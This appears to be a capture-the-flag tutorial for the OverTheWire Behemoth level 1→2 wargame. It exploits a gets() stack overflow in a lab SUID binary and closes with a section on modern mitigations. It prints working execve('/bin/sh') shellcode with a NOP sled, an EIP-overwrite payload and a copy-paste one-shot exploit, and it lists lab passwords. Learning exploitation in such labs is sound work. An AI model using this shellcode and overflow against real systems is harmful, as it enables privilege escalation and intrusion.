---
title: "OverTheWire Behemoth — Level 1 → 2"
description: "A step by step tutorial for OverTheWire Behemoth Level 1 → 2."
pubDate: "2024-08-21"
slug: "overTheWire-Behemoth-Level-1-to-2"
category: "Pwn"
series: "behemoth"
seriesOrder: 2
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "shellcode", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth2.html"
comments: true
readingTime: 6
---

## Login

Log in as **behemoth1** using the password you obtained from Level 0 → 1.

```bash
ssh behemoth1@behemoth.labs.overthewire.org -p 2221
# password: aesebootiv
```

---

## Task

There is a binary called **`/behemoth/behemoth1`**.
`/behemoth/behemoth1` is an SUID binary owned by `behemoth2`. Unlike Level 0, `ltrace` won't simply hand over a hardcoded password—the binary reads input with an unsafe C function, exposing a **stack buffer overflow**.
Our objective is to analyze the 32-bit x86 stack frame, determine the exact byte offset to the saved return address (`EIP`), and understand how control-flow redirection works on this unhardened lab binary so we can launch a `behemoth2` shell.

---

## A little bit of Theory

* **`gets(3)` reads without bounds:** `gets(char *s)` reads bytes from `stdin` until `\n` or `EOF` with **no length limit**. If the stack buffer holds 64 bytes and you supply 100 bytes, `gets()` writes straight past the buffer into adjacent stack metadata. Because it cannot be bounded safely, `gets()` was deprecated in C99 and removed in C11.
* **32-bit x86 (`cdecl`) stack frame & offset discovery:** On x86, the stack grows **downward** (toward lower addresses), whereas buffer writes fill **upward** (toward higher addresses). When `main` runs, the CPU has pushed the return address (`EIP`), saved the caller's frame pointer (`EBP`), and subtracted from `ESP` to allocate local buffers:

```
Low addresses (top of stack, ESP)
  +---------------------------------------+
  | local input buffer (~64 bytes)        |  <-- gets() writes UPWARD toward higher addresses
  +---------------------------------------+
  | compiler alignment / saved registers  |
  +---------------------------------------+
  | saved EBP (4 bytes)                   |
  +---------------------------------------+
  | saved EIP / return address (4 bytes)  |  <-- overwritten at offset 71
  +---------------------------------------+
High addresses
```

  Sending `71 * 'A' + 'BBBB'` verifies when those four `'B'` bytes (`0x42424242`) overwrite saved `EIP`.
* **Environment variables on the user stack:** During `execve()`, the Linux kernel places `argv` and `envp` strings near the top of the user-space stack. Storing an instruction sequence in `SHELLCODE` gives us a stable target region when ASLR is disabled, and prefixing it with a **NOP sled** (`0x90`, single-byte no-op instructions) absorbs small address shifts so execution slides cleanly into the `/bin/sh` `execve` sequence.
* **Little-endian return-to-env (`ret2env`):** Because x86 is **little-endian**, a 32-bit stack address such as `0xffffde80` must be written least-significant byte first (`\x80\xde\xff\xff`) into the saved `EIP` slot—and this only executes if the stack is marked readable, writable, and executable (`RWE`).

**Further reading:**

* [gets(3) manual](https://man7.org/linux/man-pages/man3/gets.3.html)
* [Buffer overflow basics](https://en.wikipedia.org/wiki/Stack_buffer_overflow)
* [Linux x86 shellcode reference](http://shell-storm.org/shellcode/)

---

## Solution

### 1. Baseline run

```bash
cd /behemoth
./behemoth1
Password: blah
Authentication failure.
Sorry.
```

Now try flooding input:

```bash
(python -c "print(128 * 'A')" | ./behemoth1)
# → Segmentation fault
```

---

### 2. Find offset with GDB

```bash
gdb -q ./behemoth1
(gdb) set disassembly-flavor intel
(gdb) disas main
```

You’ll see:

```
sub esp,0x44     ; reserves 68 bytes for input buffer
call gets@plt
```

Now feed a test pattern:

```bash
run < <(python -c "print(71*'A' + 'BBBB')")
```

EIP is now `0x42424242` → ✅ offset ≈ **71 bytes**. Why 71 instead of 68 (`0x44`)? Compilers align stack frames and often reserve a few extra bytes between the local buffer and the saved frame/return slot, so empirical verification in `gdb` is always more reliable than counting `sub esp` bytes by eye.

Remember the `ptrace` rule from Level 0 → 1: inside `gdb`, the kernel suppresses the SUID bit, so you always find the offset in `gdb` and then run the final input directly against `./behemoth1` outside the debugger.

---

### 3. Prepare shellcode in an environment variable

```bash
export SHELLCODE=$(python -c 'print(20*"\x90" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80")')
```

*This is the standard 32-bit execve("/bin/sh") shellcode, with a 20-byte NOP sled.*

---

### 4. Find address of env var

Helper program `/tmp/find_addr.c`:

```c
#include <stdio.h>
#include <stdlib.h>
int main(int argc, char *argv[]) {
    printf("%s is at %p\n", argv[1], getenv(argv[1]));
    return 0;
}
```

Compile & run:

```bash
gcc -m32 /tmp/find_addr.c -o /tmp/find_addr
/tmp/find_addr SHELLCODE
# Example output: SHELLCODE is at 0xffffde80
```

---



### 5. Exploit

*Note on `-m32` and `argv[0]` length:* Compiling `/tmp/find_addr.c` with `-m32` ensures its pointer width and initial stack layout match the 32-bit `behemoth1` binary. Even outside `gdb`, the stack address of `SHELLCODE` shifts slightly with the byte length of `argv[0]` (`./behemoth1` vs `/tmp/find_addr`, roughly 1–2 bytes per character difference in the executable path), which is why the 20-byte `0x90` NOP sled gives helpful tolerance.

Now overwrite EIP with that address (little endian):

```bash
(python -c 'import sys; sys.stdout.write("A"*71 + "\x80\xde\xff\xff")' | ./behemoth1)
```

If successful, you’ll get:

```bash
whoami
# behemoth2
cat /etc/behemoth_pass/behemoth2
# eimahquuof
```

---

## Password

```
eimahquuof
```

---

## Inspecting binary protections with `checksec`, `readelf`, and `objdump`

Before relying on a stack-resident payload, check which compiler and kernel mitigations are active on the target binary:

* `readelf -l /behemoth/behemoth1 | grep -A1 GNU_STACK` inspects stack segment permissions. On this legacy lab binary, `GNU_STACK` carries `RWE` (Readable, Writable, Executable), confirming NX/DEP is off.
* `readelf -h /behemoth/behemoth1` reports `Type: EXEC` (fixed load address, non-PIE) and `Machine: Intel 80386` (32-bit x86).
* `checksec --file=/behemoth/behemoth1` (when `checksec` or `pwntools` is installed) summarizes the full profile: **No canary**, **NX disabled**, **No PIE**, and **Partial/No RELRO**.
* `objdump -d -M intel /behemoth/behemoth1` disassembles `main` statically so you can verify `sub esp, 0x44` and the `gets@plt` call without starting `gdb`.

---

## Troubleshooting

* **Segfault or `SIGILL` instead of a shell** → adjust the return address ±16–64 bytes so execution lands inside the `0x90` NOP sled, accounting for `argv[0]` path-length differences between `/tmp/find_addr` and `./behemoth1`.
* **Wrong offset** → confirm in `gdb` that `EIP` becomes `0x42424242` cleanly (not `0x41424242`, which indicates an off-by-one padding count).
* **Still “Authentication failure”** → ensure your payload ends with `\n` or `EOF` so `gets()` returns and `main` executes `ret`.
* **Env addr mismatch** → always run `/tmp/find_addr SHELLCODE` outside `gdb`. Inside `gdb`, extra debugger environment variables (`LINES`, `COLUMNS`) and path differences shift stack addresses noticeably.
* **Shell opens and exits immediately** → when piping `python ... | ./behemoth1`, the spawned `/bin/sh` reads `stdin` from the pipe, which hits `EOF` once Python terminates unless kept open (e.g., `(cat payload; cat) | ./behemoth1`).

---

## How modern compilers and Linux prevent stack smashing

A direct `gets()` overflow into environment-variable shellcode succeeds on `/behemoth/behemoth1` only because the binary is intentionally built without modern mitigations. On contemporary Linux systems, four overlapping defenses neutralize this vulnerability class:

1. **Removing unbounded input APIs:** C11 removed `gets()` completely; modern compilers refuse or warn against it, and safe code uses bounded `fgets(buf, sizeof(buf), stdin)` or `getline()`.
2. **NX / DEP (`W^X`):** Modern ELF binaries mark `GNU_STACK` as `RW-` (non-executable). Jumping into stack memory or an environment variable raises `SIGSEGV` immediately because the CPU blocks instruction fetch from writable pages.
3. **Stack Canaries (`-fstack-protector-strong`):** GCC and Clang insert a per-process random guard word between local buffers and saved `EBP`/`EIP`, aborting via `__stack_chk_fail` before `ret` if an overflow corrupts it.
4. **ASLR + PIE (`-fPIE -pie`) & Full RELRO:** The kernel randomizes stack, heap, shared library, and binary addresses on every `execve()`, invalidating hardcoded addresses such as `0xffffde80` across runs.

---

## Copy-paste quick run (one shot)

```bash
ssh behemoth1@behemoth.labs.overthewire.org -p 2221
# password: aesebootiv

# 1) Set env var
export SHELLCODE=$(python -c 'print(20*"\x90" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80")')

# 2) Helper
cat >/tmp/find_addr.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
int main(int argc, char *argv[]) { printf("%s is at %p\n", argv[1], getenv(argv[1])); }
EOF
gcc -m32 /tmp/find_addr.c -o /tmp/find_addr
/tmp/find_addr SHELLCODE

# 3) Exploit (adjust address if needed)
cd /behemoth
(python -c 'import sys; sys.stdout.write("A"*71 + "\x80\xde\xff\xff")' | ./behemoth1)

whoami
cat /etc/behemoth_pass/behemoth2
```

---

**Congrats 🎉** You built your first **buffer overflow exploit with ret2env shellcode**, escalated to **behemoth2**, and captured the next password!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/automation/sui.gif)

